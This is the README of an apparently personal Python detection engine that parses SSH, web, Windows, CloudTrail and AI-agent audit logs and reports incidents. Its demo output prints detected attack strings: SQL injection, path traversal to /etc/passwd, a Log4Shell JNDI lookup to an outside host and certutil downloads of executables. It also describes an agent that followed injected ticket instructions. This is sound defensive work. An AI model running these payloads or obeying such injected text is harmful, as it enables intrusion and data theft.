# log-detection-engine

[![tests](https://github.com/rrahulvenkat/log-detection-engine/actions/workflows/tests.yml/badge.svg)](https://github.com/rrahulvenkat/log-detection-engine/actions/workflows/tests.yml)
[![detection-as-code](https://github.com/rrahulvenkat/log-detection-engine/actions/workflows/detection-as-code.yml/badge.svg)](https://github.com/rrahulvenkat/log-detection-engine/actions/workflows/detection-as-code.yml)

A small detection engine in Python 3.10+. It reads SSH, web server, Windows,
AWS CloudTrail and AI agent logs, turns every line into one shared event format, runs
its own Python rules **and community [Sigma](https://sigmahq.io) rules** over
all of them together, and links the alerts into incidents labelled with
MITRE ATT&CK techniques. The core has no dependencies; Sigma support is an
optional extra.

```
                                        ┌─> Python rules ─┐
log files ──> parsers ──> LogEvents ────┤                 ├──> alerts ──> correlation ──> incidents
              (format     (one shared   └─> Sigma rules ──┘               (by shared user/IP,
               detected)   format)          (YAML, via pySigma)            time gaps, sequences)
```

## What's new in 0.4

AI agents call tools, and someone has to watch what they ask for. The engine
now reads the audit log of
[AgentGuard](https://github.com/rrahulvenkat/agent-guard), which records every
tool call an agent tried and whether it was allowed. Four rules run on it:

| Rule | Level | Fires when | ATT&CK |
|---|---|---|---|
| `agent-repeated-denials` | high | an agent is denied twice in one session within an hour | T1698 Indirect Prompt Injection |
| `agent-mandate-failure` | high | its mandate is missing, invalid, revoked or another agent's | T1550.001 Application Access Token |
| `agent-rejected-escalation` | medium | a person refuses to approve an action it asked for | T1698 |
| `agent-out-of-scope` | low | it asks for a resource or tool its task was never given | T1698 |

The first three come from AgentGuard's `detect.py`. The fourth was added because
of the one real injection in AgentGuard's
[published runs](https://github.com/rrahulvenkat/agent-guard/blob/main/docs/llm-demo-output.txt):
a model followed instructions hidden in a ticket and asked for a payroll ticket
**once**, which the other three let pass.

What the agent typed can be an attacker's text, so alert summaries never repeat
it, and it can't change which rule fires.

## What's new in 0.3

Running two sets of rules raised a new question: when a Python rule and a
Sigma rule both catch the same event, is that twice as bad? No, it happened
once. So 0.3 scores it once. Two alerts are duplicates if one is from a Python
rule, the other from a Sigma rule, and they share a **time, source IP (or user,
or host) and ATT&CK technique**. The more severe one is scored, and both are
still shown, because two independent rules agreeing is worth knowing:

```
$ log-detection-engine tests/replay/aws_cloudtrail_disable_logging/attack.jsonl --sigma rules/sigma
11 Sigma rules loaded
tests/replay/aws_cloudtrail_disable_logging/attack.jsonl: cloudtrail, 2 lines, 2 events, 0 unreadable

4 alerts (2 duplicates) -> 1 incidents

[HIGH] score 75 | 2026-11-27 14:00-14:00 | ip:203.0.113.77, user:carol
  story:      Defense Impairment
  techniques: T1685.002
    14:00:00 high     carol ran StopLogging from 203.0.113.77
    14:00:00 medium   AWS CloudTrail Important Change: carol: StopLogging (Sigma rule by vitaliy0x1) (duplicate: not scored)
    14:00:40 high     carol ran DeleteTrail from 203.0.113.77
    14:00:40 medium   AWS CloudTrail Important Change: carol: DeleteTrail (Sigma rule by vitaliy0x1) (duplicate: not scored)
```

Version 0.2 scored this 128 for two actions. Each alert can cancel out at most
one other, because web logs only record whole seconds: a path traversal and an
SQL injection from one IP in the same second look alike by those three values,
and when the Python rules catch both, both still count.

## What's new in 0.2

Version 0.1 put four very different logs into one event format, so that one
brute-force rule could catch SSH, RDP, cloud and website password guessing.
That shared format is also what's needed to run rules written by *other
people*: translate their field names once per log source, and every rule for
that source works. So 0.2 adds [Sigma rules](#sigma-rules), and a
[pipeline](#detection-as-code) that tests every rule change.

| | 0.1 | 0.2 |
|---|---|---|
| Rules | 14 Python rules | the same 14, plus 11 community Sigma rules |
| Adding a detection | write a Python class | or drop in a Sigma YAML file, unmodified |
| Windows process events | Security 4688 | also Sysmon 1 |
| Testing a rule change | unit tests | also replayed against attack and benign logs in CI |
| ATT&CK labels | v18 | v19 |

See the [changelog](CHANGELOG.md) for the details.

## What it looks like

A made-up attack on a web shop behind a load balancer (the demo in
[web.py](detection_engine/web.py)): a scanner, SQL injection and path
traversal that got answers, a Log4Shell probe, and WordPress password
guessing that ends in a login. 52 requests become 10 alerts and 3
incidents:

```
$ log-detection-engine access.log --trust-proxy 10.0.0.2
access.log: web-access, 52 lines, 52 events, 0 unreadable

10 alerts -> 3 incidents

[CRITICAL] score 100 | 2026-11-27 14:05-14:05 | ip:198.51.100.99
  story:      Credential Access
  techniques: T1110
    14:05:20 high     5 failed logins from 198.51.100.99 in 20s
    14:05:45 critical 198.51.100.99 logged in after a brute-force attempt

[HIGH] score 94 | 2026-11-27 14:01-14:02 | ip:203.0.113.66
  story:      Reconnaissance -> Initial Access
  techniques: T1190, T1595.002, T1595.003
  sequence:   web recon then attack
    14:01:00 low      203.0.113.66 is using nikto (Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:0)
    14:01:09 low      sensitive-file from 203.0.113.66: GET /config.php.bak -> 404 (refused)
    14:01:19 medium   203.0.113.66 asked for 20 missing paths in 19s (e.g. /.env, /.git/HEAD, /admin)
    14:02:00 medium   sql-injection from 203.0.113.66: GET /products?id=3 UNION SELECT username,password FROM users-- -> 500 (server error: the input reached something)
    14:02:05 high     sql-injection from 203.0.113.66: GET /products?id=3 UNION SELECT username,password FROM users-- -> 200 (answered normally: check whether it worked, encoded 2x)
    14:02:20 high     path-traversal from 203.0.113.66: GET /download?file=../../etc/passwd -> 200 (answered normally: check whether it worked, encoded 2x)
    14:02:20 high     sensitive-file from 203.0.113.66: GET /download?file=../../etc/passwd -> 200 (answered normally: check whether it worked, encoded 2x)

[MEDIUM] score 25 | 2026-11-27 14:02-14:02 | ip:198.51.100.77
  story:      Initial Access
  techniques: T1190
    14:02:30 medium   log4shell from 198.51.100.77: GET / with user agent ${jndi:ldap://203.0.113.200:1389/Exploit} -> 200 (in a header: the status can't tell if it worked)
```

The scanner's seven alerts become one incident, told as a story
(reconnaissance, then initial access) that matches a known sequence. The
password guesser is CRITICAL because it got in. Without
`--trust-proxy`, the guessing and the customers' logins would all be
blamed on the load balancer.

## Sigma rules

[Sigma](https://github.com/SigmaHQ/sigma) is the open format security teams
use to share detections. Its rules name fields the way each log source does;
the engine has one name for each thing. A
[pySigma](https://github.com/SigmaHQ/pySigma) processing pipeline
([sigma_rules.py](detection_engine/sigma_rules.py)) translates between them,
so the rule files never need editing:

| Log | Sigma field | Engine field |
|---|---|---|
| Windows (4688 and Sysmon 1) | `Image`, `CommandLine`, `ParentImage` | `process`, `command_line`, `parent` |
| Windows (Sysmon 1 only) | `OriginalFileName`, `Hashes` | `original_file_name`, `hashes` |
| Windows (any) | `EventID`, `Provider_Name` | `event_id`, `provider` |
| CloudTrail | `eventName`, `sourceIPAddress` | `event`, `src_ip` |
| CloudTrail | `requestParameters.userName` and other nested fields | the original record |
| Web | `cs-uri-query` | `query` (decoded) **or** `raw_query` (as sent) |
| Web | `sc-status`, `cs-user-agent` | `status`, `agent` |

For example, SigmaHQ's certutil rule says (shortened):

```yaml
selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
selection_flags:
    CommandLine|contains: ['urlcache ', 'verifyctl ', 'URL ']
selection_http:
    CommandLine|contains: 'http'
condition: all of selection_*
```

It catches a download logged by Windows (4688), and a second one logged by
Sysmon where certutil had been renamed to `cu.exe`. No Python rule knows
either:

```
$ log-detection-engine tests/replay/proc_creation_win_certutil_download/attack.xml --sigma rules/sigma
11 Sigma rules loaded
tests/replay/proc_creation_win_certutil_download/attack.xml: windows-xml, 2 lines, 2 events, 0 unreadable

2 alerts -> 1 incidents

[MEDIUM] score 38 | 2026-11-27 14:00-14:00 | user:alice
  story:      Stealth
  techniques: T1027, T1105
  hosts:      WS17.corp.example
    14:00:00 medium   Suspicious Download Via Certutil.EXE: alice on WS17.corp.example: certutil.exe -urlcache -split -f http://203.0.113.50/a.exe C:\Users\Public\a.exe (Sigma rule by Florian Roth (Nextron Systems), Jonhnathan Ribeiro, oscd.community, Nasreddine Bencherchali (Nextron Systems))
    14:00:40 medium   Suspicious Download Via Certutil.EXE: alice on WS17.corp.example: cu.exe -verifyctl -split -f http://203.0.113.50/b.exe (Sigma rule by Florian Roth (Nextron Systems), Jonhnathan Ribeiro, oscd.community, Nasreddine Bencherchali (Nextron Systems))
```

**A rule that can't match is refused, not ignored.** A rule that asks for a
field, log source or event ID the engine doesn't have would load happily and
never fire, which looks like coverage but isn't. Loading stops instead, and
says why:

```
sigma:example: field 'LogonType' isn't one this engine keeps for that log source
```

The rules are SigmaHQ's, under the Detection Rule License 1.1
([sources](rules/sigma/README.md)).

## Detection-as-Code

Rules are treated like code: a change is tested before it's trusted. Every
Sigma rule has a folder of the same name with two made-up logs, and so do the
four rules for AI agents (their logs were written by AgentGuard itself):

```
rules/sigma/windows/proc_creation_win_whoami_priv_discovery.yml
tests/replay/proc_creation_win_whoami_priv_discovery/attack.xml    the rule must fire on every event
tests/replay/proc_creation_win_whoami_priv_discovery/benign.xml    look-alikes: NO rule may fire
```

When a rule, a replay log or the engine changes,
[GitHub Actions](.github/workflows/detection-as-code.yml) runs
[eval/replay.py](eval/replay.py). Each benign log goes through **every** rule,
Sigma and Python, so a new rule is also checked against the normal traffic of
all the others. The run fails if a rule misses its attack, if anything fires
on a benign event, or if a rule has no logs. The start of its report:

> | | |
> |---|---|
> | Rules loaded | **29** (11 Sigma, 18 Python) |
> | Sigma rules that caught their attack log | 11 of 11 |
> | Python rules with replay logs that caught their attack | 4 of 4 |
> | False-positive rate | **0.0%** (0 of 50 benign events raised an alert) |
> | MITRE ATT&CK tactics covered | **12** |

The rate is measured on each run. It means "no known look-alike sets off a
rule", **not** "no false alarms in production": 50 test events can't
show that.

**To add a rule:** put the `.yml` under `rules/sigma/`, add
`tests/replay/<same name>/` with one `attack` and one `benign` file (`.xml`,
`.jsonl` or `.txt`; `*.log` is git-ignored), and run `python eval/replay.py`.

## On real logs

Made-up demos only show that the rules do what I meant. So the engine was
also run on three public datasets of real logs
([eval/real_data.py](eval/real_data.py) downloads them into the git-ignored
`data/` folder; full report with IPs masked:
[results/REAL_DATA.md](results/REAL_DATA.md)):

| Dataset | What it is | Answer key? |
|---|---|---|
| [Loghub OpenSSH](https://github.com/logpai/loghub/tree/master/OpenSSH) | 2,000 lines from a real SSH server under attack | **yes**: Loghub labels every line's message type |
| [Elastic apache_logs](https://github.com/elastic/examples/tree/master/Common%20Data%20Formats/apache_logs) | 10,000 access-log lines from a real website, May 2015 | no: alerts reviewed by hand |
| [SecRepo](http://www.secrepo.com/self.logs/) access logs | another real website, 1-7 March 2017 (8,044 lines) | no: **held out**, chosen before looking and run once, after the fixes |

**The first run found six real problems:**

| | first run | after the fixes |
|---|---|---|
| SSH attempts counted (answer key: 532) | 521 | **532** |
| SSH brute-force IPs found (answer key: 11) | 9 | **11**, no false alarms |
| SSH incidents | **1**: all 9 attackers merged | 11, one per attacker, each HIGH |
| Elastic: false alarms | 2 of 2 alerts | **0** |
| Elastic: WordPress and admin-panel probing by 34 IPs over 4 days | missed | caught (one WordPress alert) |

1. **`message repeated 5 times: [ Failed password ... ]` counted as 1
   attempt.** It hid both missed SSH attackers. The SSH tools in my
   [ssh-detection-eval](https://github.com/rrahulvenkat/ssh-detection-eval)
   series had found and fixed this, but the fix never reached the lesson
   code this engine was copied from.
2. **A username starting with a space** (`invalid user  0101`) wasn't read.
   Usernames are now matched greedily and the IP taken from the last
   `from <ip> port <n>`, which also stops a fake IP in the username from
   framing someone else.
3. **Correlation merged strangers.** The 9 attackers all guessed `root` and
   `admin`, and correlation linked alerts that share a user, so 9 unrelated
   attackers became one incident. A failed login's username is the
   attacker's guess, not who they are, so failed logins now link by IP
   only.
4. **An incident could be rated below its own alert.** One HIGH brute-force
   alert scored as a MEDIUM incident, so a server with 11 attackers exited
   with "nothing serious". An incident is now never below its worst alert.
5. **Both web alerts were false positives:** browser user agents such as
   `Opera Mini/2.1; U; id)`, where `id` is the language code for
   Indonesian, matched the command-injection pattern. Command injection is
   no longer looked for in user agents (Shellshock still is).
6. **Botnet-style probing slipped past every per-IP rule.** Dozens of IPs
   each asked for `/wp-login.php` or `/administrator/` once or twice. A new
   rule counts *different IPs* getting 404s for software the site doesn't
   run.

**The held-out week** (run after the fixes): 2 alerts, both real. 173 IPs
probed for WordPress over the week, and one IP enumerated log-archive file
names (20 misses in 29 seconds; probably a download script on a site that
publishes datasets, so real behaviour but not an attack). The review also
found what the engine **missed**: a probe for SQL errors made only of
quotes, a few WordPress plugin and PrestaShop exploit paths, each a single
request answered with 404. And the probing alert fires once at 5 IPs, so it
reports "5 different IPs" for a campaign that reached 173.

**Read this with care:** fixes 1-6 were made after seeing the SSH and
Elastic data, so their scores there aren't independent. That's why the
SecRepo week was held out. CloudTrail hasn't been tested on real data yet.

### Windows: EVTX-ATTACK-SAMPLES

[EVTX-ATTACK-SAMPLES](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES) is
a public collection of 278 Windows event logs, each recorded while one
attack technique was carried out. The engine reads them through its new
`.evtx` converter ([eval/windows_samples.py](eval/windows_samples.py);
report: [results/WINDOWS_SAMPLES.md](results/WINDOWS_SAMPLES.md)). The files
are GPL-3.0, so they're downloaded into `data/` and never committed.

All 278 files converted (37,364 records, none damaged). Most are Sysmon or
PowerShell logs. Version 0.1 read events in 38 of them; with Sysmon process
creation, 0.2 reads events in 182.

**The answer key**, written from the file names before the first run: the
6 samples whose technique the engine claims to detect.

| Sample | Rule | first run | after the fixes |
|---|---|---|---|
| Security log cleared (1102) | log-cleared | caught | caught |
| System log cleared (104) | log-cleared | **missed** | caught |
| Guest added to Administrators (4732) | new-admin | caught | caught |
| Fake computer account created (4720) | new-admin | caught | caught |
| Remote service running plain `cmd.exe` (7045) | suspicious-service | **missed** | caught |
| Service running `%COMSPEC% /c ...` into a named pipe (7045) | suspicious-service | caught | caught |

The real data found **four problems**:

7. **The engine crashed.** Windows console and service logons have no IP,
   and the new-IP rule put `None` into its list of a user's IPs, then
   failed while printing it. Logins without an IP are now skipped by that
   rule.
8. **Only the Security log's clearing was known.** Event 104 means another
   log was cleared (the System log here). It's now read, but only from the
   Event Log service: event IDs are only unique per provider, and Remote
   Desktop uses 104 for something else.
9. **A service that was just `cmd.exe` passed.** The rule wanted `cmd.exe /c`.
   A shell or script host anywhere in a service's path now counts, and so
   does a path with no folder at all (`calc.exe`): real services are
   registered with a full path.
10. **"IEUser added None to Administrators".** When a local account or a
    built-in identity joins a group, Windows names the member only by its
    SID. The alert now falls back to the SID and names the well-known ones:
    here, the built-in Guest account and NETWORK SERVICE, as the sample's
    name says.

**Every other alert in 0.1** (24 files) was the same real event: the log being
cleared, apparently by whoever recorded each sample, before starting. They
are true detections of a real clearing, not of the technique the file is
named after. So on these files the engine raised **no false alarms**, but
a log that is routinely cleared before testing teaches little about noise.
The second run's 6 of 6 isn't independent either: two rules were fixed
after the first run missed those files.

**What 0.2 added.** The answer key is still 6 of 6. Reading Sysmon let the
encoded-PowerShell rule catch one more real attack, a web server's account
running a hidden script. The Sigma rules raised 5 alerts in 4 files, all of
them correct when reviewed by hand:

| Sample | Sigma rule caught |
|---|---|
| `PanacheSysmon_vs_AtomicRedTeam01` | `vssadmin delete shadows` and `wbadmin delete catalog` |
| `panache_sysmon_vs_EDRTestingScript` | a certutil download |
| `sysmon_10_1_memdump_comsvcs_minidump` | a memory dump through `comsvcs.dll` |
| `sysmon_13_1_compmgmtlauncherUACBypass` | `whoami /priv` after a UAC bypass |

A separate text search of the process and service events for the same tools
found no attack these rules should have caught and didn't. The other seven
Sigma rules (five for AWS and web logs, PsExec services, tasks run from Temp)
had nothing to catch here, so only the made-up logs test them.

## What it detects

| Log | Parser | Detections |
|---|---|---|
| SSH (syslog `auth.log`) | `SyslogSSHParser` | brute force, login after brute force, login from a new IP |
| Web access logs (Apache/Nginx "combined") | `WebAccessParser` | SQL injection, path traversal, XSS, command injection, Log4Shell, Shellshock, sensitive files (rated by the response status), scanner tools, wordlist scanning, probing spread across many IPs, login-form brute force |
| Windows event logs, Sysmon process creation (`.evtx`, or `wevtutil` XML) | `WindowsEventParser` | RDP brute force, cleared logs (Security and others), new admins, suspicious services, encoded PowerShell |
| AWS CloudTrail (JSON lines) | `CloudTrailParser` | console login without MFA, sensitive actions (new keys, policies, logging turned off) |
| AI agent tool calls (AgentGuard, JSON lines) | `AgentAuditParser` | repeated denials, mandate failures, actions a person rejected, requests outside the task |
| any | | unusual login volume and unusual hours, against each user's own baseline |

With `--sigma rules/sigma`, also: certutil downloads, shadow copy deletion,
LSASS dumps through `comsvcs.dll`, scheduled tasks run from Temp,
`whoami /priv`, PsExec services, CloudTrail or VPC flow logs being disabled,
login profile changes, JNDI exploit paths and path traversal.

The rules don't care where an event came from: the same `BruteForceRule`
catches SSH, RDP, cloud console and website password guessing.

## Running it

```bash
pip install -e .                                        # from this folder
pip install -e ".[evtx]"                                # also read Windows .evtx files
pip install -e ".[sigma]"                               # also run Sigma rules
log-detection-engine access.log --trust-proxy 10.0.0.2  # or: python -m detection_engine ...
log-detection-engine auth.log security.xml --year 2026 --alerts
log-detection-engine Security.evtx                      # .evtx is converted on the fly
log-detection-engine security.xml --sigma rules/sigma   # Python and Sigma rules together
log-detection-engine trail.jsonl --sigma rules/sigma --no-dedup  # score an event once per rule that caught it
python -m detection_engine.evtx Security.evtx > s.xml   # or convert it to XML lines
python -m detection_engine.web                      # the web demo: an attack on a shop
python -m detection_engine.windows                  # the Windows demo: an RDP intrusion
pytest                                              # or: python tests/test_engine.py
python eval/replay.py                               # replay every Sigma rule's logs (needs [sigma])
python eval/real_data.py --download                 # the real-data evaluations
python eval/windows_samples.py --download           # (needs the [evtx] and [sigma] extras)
```

Each file's format is detected on its own, then events from every file go
through the rules together, so one attacker seen in two logs becomes one
incident. Exit codes: `0` nothing HIGH or above, `1` a HIGH or CRITICAL
incident, `2` an error (including a Sigma rule that can't be used).

`--trust-proxy` names your load balancers. Without it, `X-Forwarded-For`
is ignored, because from the internet it's a header anyone can type.

## Layout

| Module | What's in it |
|---|---|
| `events.py` | `LogEvent`, the shared format |
| `parsers.py` | `LogParser` (the shared parsing steps), SSH and CloudTrail parsers, `detect_parser()` |
| `rules.py` | `Rule`, `Alert`, `Severity`, `Timeline`, `DetectionEngine`, the core rules |
| `stats.py` | robust z-scores (median and MAD) for baselines |
| `baselines.py` | rules that learn what's normal per user |
| `evtx.py` | Windows `.evtx` files to one-event-per-line XML (optional `python-evtx`) |
| `correlation.py` | linking alerts (union-find), splitting by time gaps, risk scores, duplicates, ATT&CK labels, sequences |
| `agent.py` | the parser and rules for AI agents' tool calls |
| `windows.py`, `web.py` | a parser and rules for each, with a demo and tests |
| `sigma_rules.py` | Sigma rules: field mapping (pySigma pipeline) and evaluation (optional `pysigma`) |
| `__main__.py` | the command line |

Outside the package: `rules/sigma/` holds the Sigma rules, `tests/replay/`
their logs, and `eval/` the replay check and the real-data evaluations.

## Where it came from

I built this while learning Python, and the design is taught step by step
in my [python_learning_journey](https://github.com/rrahulvenkat/python_learning_journey)
lessons: [oop/](https://github.com/rrahulvenkat/python_learning_journey/tree/main/oop) (classes, inheritance, polymorphism) and
[statistics_and_baselines.py](https://github.com/rrahulvenkat/python_learning_journey/tree/main/fundamentals/statistics_and_baselines.py).
`events.py`, `parsers.py`, `rules.py` and `stats.py` started as **copies**
of the parts the engine needs, so the engine runs on its own and editing
a lesson can't break it. The copies are the engine's now: fix bugs here,
and expect the lessons and the engine to differ over time. Version 0.2 is the
first step beyond the lessons: running other people's rules, not only mine.

## Limits

- Every file is read into memory; it isn't built for gigabytes of logs.
- Real logs belong in `data/`, which is git-ignored (so is `*.log`).
- Access logs don't record POST bodies or most headers, so attacks sent
  there are invisible (see section 8 of `web.py`).
- Sigma support covers Windows process creation, the Windows Security and
  System logs, CloudTrail and web access logs, and only the fields listed in
  `sigma_rules.py`. Sigma correlation rules aren't supported.
- Duplicates are matched by time, IP and technique, not by log line. If a
  Python rule catches one attack and only a Sigma rule catches a *different* one
  with the same technique, from the same IP in the same second, they are scored
  once. Both are still shown.
- A host that logs both 4688 and Sysmon 1 raises process alerts twice, and both
  are scored: the two records have slightly different times.
- Signatures catch the bulk of automated attacks, not a patient attacker.
- The demos use made-up logs (documentation and private IP ranges only).
  Real data has been tested for SSH, web and Windows logs (above); only
  the SSH data has a full answer key, and CloudTrail hasn't been tested.

## Next steps

- **Test the agent rules on more real sessions.** Only a few exist, with one real
  injection between them, and `agent-out-of-scope` was written after seeing it.
- **Count a process once when Windows and Sysmon both log it.** Security 4688
  and Sysmon 1 describe the same process start with slightly different times,
  so today's duplicate check misses the pair. Matching them needs a small time
  window plus the host, the process and its command line, without merging a
  command that really ran twice.
- **Test CloudTrail on real logs.** It's the only log type that has only seen
  made-up data. The aim: a public dataset, an answer key written before the
  first run, and a report of what was missed.
